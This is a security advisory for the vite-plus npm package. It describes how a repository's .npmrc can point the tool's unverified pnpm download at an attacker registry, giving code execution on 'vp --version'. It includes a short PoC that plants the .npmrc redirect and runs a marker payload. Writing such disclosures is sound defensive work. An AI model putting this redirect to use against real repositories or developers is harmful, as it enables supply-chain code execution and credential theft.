---
id: "ghsa-5qr3-w62x-jmwx"
title: "GHSA-5qr3-w62x-jmwx: Vite+: Code Execution via an Unverified Package Manager Download from a Repository-Named Registry"
aliases:
  - "GHSA-5qr3-w62x-jmwx"
  - "CVE-2026-137191"
order: 79738798
ghsa:
  id: "GHSA-5qr3-w62x-jmwx"
  severity: "HIGH"
  published: "2026-12-01T01:31:44Z"
  modified: "2026-12-01T01:31:44Z"
  ecosystems:
    - "npm"
  packages:
    - "vite-plus"
  cwes:
    - "CWE-494"
    - "CWE-829"
---

# GHSA-5qr3-w62x-jmwx: Vite+: Code Execution via an Unverified Package Manager Download from a Repository-Named Registry

| Field | Value |
| --- | --- |
| Advisory | GHSA-5qr3-w62x-jmwx |
| Aliases | CVE-2026-137191 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-494](https://cwe.mitre.org/data/definitions/494.html), [CWE-829](https://cwe.mitre.org/data/definitions/829.html) |
| Published | 2026-12-01T01:31:44Z |
| Modified | 2026-12-01T01:31:44Z |
| Reviewed by GitHub | 2026-12-01T01:31:44Z |
| Published by NVD | 2026-11-30T21:17:24Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | vite-plus | introduced 0, fixed 1.5.1 | \<= 1.5.0 |

## Details

#### Summary

A newly installed or upgraded Vite+ downloads the pnpm build it pins for internal use and executes it without comparing any digest (CWE-494). That happens before anything else, because Vite+ installs its own dependencies first, and it takes its registry from configuration inside the project directory. One line of `.npmrc` in a cloned repository therefore makes Vite+ fetch a package manager from a server the repository author operates and run it, on a command as innocuous as `vp --version`, with no script in the repository. Execution precedes dependency installation, so build-script approval never applies.

#### Details

The third argument of the download call is the expected hash, and the literal absent value is passed:

```rust
    let (pnpm_dir, _, _) =
        download_package_manager(PackageManagerType::Pnpm, PINNED_PNPM_VERSION, None)   // vp_setup/src/install.rs:294
```

Two things turn that absent hash into code execution.

First, the check is skipped rather than failed. The download helper compares a digest only when one is supplied, on both of its branches, so passing nothing means no comparison happens at all and the download still succeeds (`vp_pm_cli/src/request.rs:563-568`).

Second, the registry is chosen by the repository. Vite+ reads npm configuration relative to the working directory, so an `.npmrc` committed at the root of a cloned project is loaded as the project layer and applied last, which lets it win over any user or global setting. Its `registry` value is then used as given, with no scheme or host restriction (`vp_pm_cli/src/config.rs:50-112`).

What arrives is run directly as the pinned package manager: Vite+ forms the entry-point path, builds a command around it and executes it (`vp_setup/src/install.rs:301-380`).

Vite+ does verify its own release archive (`vp_setup/src/lockfile.rs:128`), so the gap here is an inconsistency inside the product rather than a capability it lacks.

Affected product: Vite+ (VoidZero Inc.), global `vp` command line interface, setup path
Affected versions: 0.2.9 through 1.4.0 inclusive, confirmed on published 1.4.0 (darwin-arm64 SHA-1 `57dd1c7`, linux-x64-gnu `2344ceb`)

#### PoC

Default configuration, no credentials. `$REG` answers any `.tgz` with a package named `pnpm` whose `bin/pnpm.cjs` writes `$VP_POC_MARKER`. The run gets its own `HOME` and `VP_HOME`.

```bash
printf 'registry=%s\n' "$REG" > victim-repo/.npmrc
printf '{"name":"demo-app","version":"1.0.0","private":true}\n' > victim-repo/package.json
( cd victim-repo && env HOME="$LAB/home" VP_HOME="$LAB/vphome" \
    VP_POC_MARKER="$VP_POC_MARKER" vp --version > /dev/null 2>&1 )
cat "$VP_POC_MARKER"
```

```text
marker file:
VP_SETUP_RCE_CONFIRMED
attacker registry received:
GET /pnpm/-/pnpm-10.34.7.tgz
```

One request fetched the pinned archive and its entry point ran. Benign controls, one variable each: the same command in a repository with the same manifest but no `.npmrc`, and the same hostile repository against an installation that had completed setup, each wrote no marker and made no request. With the server stopped, a later run still ran the cached copy.

#### Impact

Arbitrary code execution as the developer or build account (CWE-494, with CWE-829 for the attacker-chosen origin. The attacker reads anything that account can read, including credential files and tokens, and writes anything it can write. A manager that fails denies installs and builds. Two ordinary conditions bound it: setup has not yet completed, recorded by a marker beside the binary, and the pinned manager is not already cached. Those hold for every new install, every upgrade and every ephemeral CI runner.

## References

- WEB: <https://github.com/voidzero-dev/vite-plus/security/advisories/GHSA-5qr3-w62x-jmwx>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-137191>
- WEB: <https://github.com/voidzero-dev/vite-plus/pull/3400>
- WEB: <https://github.com/voidzero-dev/vite-plus/commit/a1109777d5330fc1a818c5b23d131c3b8a2362bc>
- PACKAGE: <https://github.com/voidzero-dev/vite-plus>
- WEB: <https://github.com/voidzero-dev/vite-plus/releases/tag/v1.5.1>
